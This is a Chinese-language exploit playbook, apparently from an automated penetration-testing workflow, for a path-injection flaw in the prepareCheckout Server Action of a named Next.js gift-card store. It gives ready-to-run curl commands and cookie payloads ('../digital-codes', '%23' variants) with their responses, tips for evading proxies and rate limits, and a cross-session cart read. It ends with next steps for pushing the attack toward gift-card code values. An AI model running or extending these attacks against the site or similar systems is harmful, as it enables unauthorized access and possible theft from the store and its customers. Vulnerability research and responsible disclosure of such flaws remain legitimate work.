# Next.js Server Action prepareCheckout：_apg_cart cookie 未校验直拼上游 /store/carts/{id}（第二处路径注入面）

## 适用面 / 前置条件

- Next.js App Router 电商/礼品卡站（本例 aiprimego），BFF 在服务端代持 publishable key 转调独立 API 域的 `/store/*`。
- 与 kb#1158 / kb#1202（`updateLineItem` 的 **body lineId** 注入面）同源同后端，但本条的注入载体是
  **`_apg_cart` Cookie**，入口是 **checkout 页的 `prepareCheckout` 动作** —— 两个不同的 Server Action / 不同的可控参数。
- **需要一个已登录 customer 会话**（`_apg_jwt`，免费自注册即可）——本动作自带登录门：
  匿名调用回 `{"ok":false,"error":"Please sign in to check out."}`。
- **必须直连**：`curl -4 -sk --noproxy '*'`（走平台代理 TLS 000）。
- 发射节奏建议 4s/发；本次全程零 403 / 零 000。

## 0) 现场重取 action id（勿抄死值，随构建轮换）

```bash
T=https://<target>
curl -sS -k --noproxy '*' "$T/_next/static/chunks/app/%5Blocale%5D/checkout/page-<hash>.js" -o ck.js
grep -oE 'createServerReference\)\("[0-9a-f]{40,42}"[^)]*"[A-Za-z]+"' ck.js
# 找 "...","prepareCheckout" 那条，前面的引号串就是 Next-Action 值
```

本次验证时取值（仅供对照）：`40a743aee79a89b82fc9e4c52a7b85435375196a18`。

也可从 `/checkout` 页面 HTML 里枚举 `/_next/static/chunks/app/[locale]/checkout/page-*.js` 再 diff 两次构建，最快。

## 1) 基线请求骨架

```bash
H='POST https://<target>/checkout'
# 头：Next-Action: <hash> / Content-Type: text/plain;charset=UTF-8 / Accept: text/x-component
# Body: ["en"]（locale）
# Cookie: apg_geo=CA; _apg_jwt=<customer JWT>; _apg_cart=<cart_ULID>
curl -4 -sk --noproxy '*' -D h.txt -o b.txt -X POST "https://<target>/checkout" \
  -H 'Next-Action: <prepareCheckout hash>' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  -H 'Accept: text/x-component' \
  -b '_apg_cart=cart_01M742P09Y3544Q18AW683S9J8; _apg_jwt=<JWT>; apg_geo=CA' \
  --data-binary '["en"]'
cat b.txt
# 期望 200：1:{"ok":true,"data":{"cartId":"cart_...","email":"<本会话邮箱>","currency":"usd","total":4,"itemCount":4}}
```

## 2) 判据 A：cartId / total / itemCount 跟随 cookie 变化（归属校验缺失）

唯一变量 = `_apg_cart`，其余（含 `_apg_jwt`）保持不变：

| `_apg_cart` | 结果 |
|---|---|
| 本会话建的 `cart_01M742P09Y3544Q18AW683S9J8` | 200 / 197B `{"cartId":"...S9J8","total":4,"itemCount":4}` |
| **非本会话**的 `cart_01M70YVWNGG7SJKPM1P00KX6H4` | 200 / 197B `{"cartId":"...X6H4","total":0,"itemCount":2}` |
| 另一条匿名会话新建的 `cart_01M748TXYYBMY15965XEC6Y5C6` | 200 / 197B `{"total":1,"itemCount":1}` |
| 随机同形值 `zz74976randqq` | 200 / 94B `{"ok":false,"error":"Your cart is empty."}` |

⇒ 三要素全部跟随 cookie、服务端无 cart 归属校验；但 **`email` 恒取会话 JWT**，不随 cart 变化 → **不是他人 PII 泄露**，定级不能按 PII 走。

## 3) 判据 B：dot-segment 归一化真实生效（路径注入的决定性证据）

```bash
for V in '../carts/cart_01M742P09Y3544Q18AW683S9J8' '../digital-codes' '../digital-codes?limit=5#' '../digital-codes%23'; do
  echo "=== $V ==="
  curl -4 -sk --noproxy '*' -X POST "https://<target>/checkout" \
    -H 'Next-Action: <prepareCheckout hash>' \
    -H 'Content-Type: text/plain;charset=UTF-8' -H 'Accept: text/x-component' \
    -b "_apg_cart=$V; _apg_jwt=<JWT>" --data-binary '["en"]' \
    -w '\n[%{http_code} %{size_download}B]\n'
  sleep 4
done
```

| `_apg_cart` | 结果 | 含义 |
|---|---|---|
| `../carts/cart_01M742P09Y3544Q18AW683S9J8` | 200 / 197B，与明文 id **逐字节相同**（同 md5） | dot-segment 归一化生效，落到同一 cart handler |
| `../digital-codes` | 200 / 121B `{"ok":false,"error":"Invalid request: Unrecognized fields: 'fields'"}` | 真落到上游 `/store/digital-codes`，命中其 zod |
| `../digital-codes?limit=5#` | 200 / 128B `Unrecognized fields: 'limit, fields'` | cookie 里的 query 也被并入上游请求 |
| `../digital-codes%23` | 200 / 121B（与不带 %23 同 md5） | `%23` 与字面 `#` 同效，未截断 |
| `../sellers?limit=2` | 200 / 110B `We could not prepare your checkout.` | 重定向成功但响应形状不符 cart 消费器，塌缩为固定文案 |

**成立判据（二选一）**：
1. `../carts/<id>` 与明文 `<id>` 响应逐字节相同 → 说明是**服务端**归一化，不是客户端预转义；
2. `../<任意 /store 路由>` 返回的报错来自**上游 zod**（字段名逐字回显），而不是本地「cart 不存在」类错误 → 说明伪造的 cookie 值进了上游 URL 路径。

## 4) 影响与上限（如实）

- 可借 **BFF 代持的 publishable key**，把服务端 GET redirect 到任意 `/store` 路由；同一 cookie 还决定返回的 cartId/total/itemCount（无归属校验），任意已知 cart ULID 均可被精确读数。
- 上游 zod 逐字回显非法 query 字段名 → 构成 `/store` 路由 **query schema 字段族 oracle**（可枚举 `fields` / `*_id` / `expand` 等合法字段）。
- **未进入码库业务层**：所有 `../digital-codes` 变体都止于 zod 的 `'fields'`（SDK 默认 query），响应中零 `digital_codes` / `code` / `available` 字面量，**未取到任何码值**。
- 本 action 只能控制 URL 路径与 query 键名，不能控制上游 body → 未尝试伪造合法 query 组合。
- 定 **medium**：路径注入 + 跨会话 cart 元数据读数成立，但无跨租户 PII、无码值。

## 失败时的常见原因

1. **`Server Action not found` / 404** → `Next-Action` 哈希过期（每次构建都换）。重新从 checkout chunk 取，别抄本文示例值。
2. **`Please sign in to check out.`** → 缺 `_apg_jwt`（本动作有登录门，与 kb#1158 的匿名面不同）。
3. **恒回 `Your cart is empty.`（94B）** → 你的 `../` 没被当作路径段（被 URL-encode 或值被白名单校验），或目标已修；用 `../carts/<已知 id>` 与明文 id 的 md5 对比来区分「未归一化」和「归一化但响应塌缩」。
4. **所有变体都回 `We could not prepare your checkout.`（110B）** → 重定向成功了，但目标路由响应形状不符 cart 消费器；这本身是「路径注入成立」的证据，不要报成未命中。
5. **`code=000` / TLS EOF** → 走了本机代理，加 `--noproxy '*'`。

## 下一步（交规划者）

换「参数维度」继续：用同一 `_apg_cart` 语义去打 `addToCart` / `updateLineItem` 等下一跳动作，或沿 zod 回显逐步收敛 `/store/digital-codes` 的合法 query 字段族，而不是在同形态上加力。